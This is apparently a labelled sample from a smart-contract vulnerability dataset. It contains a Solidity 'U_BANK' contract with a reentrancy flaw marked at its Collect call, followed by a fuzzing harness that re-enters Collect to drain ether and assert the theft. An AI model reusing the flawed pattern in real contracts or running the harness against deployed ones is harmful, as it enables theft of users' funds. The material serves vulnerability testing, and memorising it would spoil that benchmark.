/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 29
 */

pragma solidity ^0.4.25;

contract U_BANK
{
    function Put(uint _unlockTime)
    public
    payable
    {
        var acc = Acc[msg.sender];
        acc.balance += msg.value;
        acc.unlockTime = _unlockTime>now?_unlockTime:now;
        LogFile.AddMessage(msg.sender,msg.value,"Put");
    }

    function Collect(uint _am)
    public
    payable
    {
        var acc = Acc[msg.sender];
        if( acc.balance>=MinSum && acc.balance>=_am && now>acc.unlockTime)
        {
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                acc.balance-=_am;
                LogFile.AddMessage(msg.sender,_am,"Collect");
            }
        }
    }

    function() 
    public 
    payable
    {
        Put(0);
    }

    struct Holder   
    {
        uint unlockTime;
        uint balance;
    }

    mapping (address => Holder) public Acc;

    Log LogFile;

    uint public MinSum = 2 ether;    

    function U_BANK(address log) public{
        LogFile = Log(log);
    }
}


contract Log 
{
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }

    Message[] public History;

    Message LastMsg;

    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.25;

contract EchidnaHarness {
    U_BANK public bank;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        Log log = new Log();
        bank = new U_BANK(address(log));
        bank.Put.value(3 ether)(now);  // attacker deposits 3 ETH
        deposited = 3 ether;
    }

    function attack() public {
        bank.Collect(2 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(bank).balance >= 2 ether) {
            bank.Collect(2 ether); // re-enter before balance is decremented
        }
    }
}
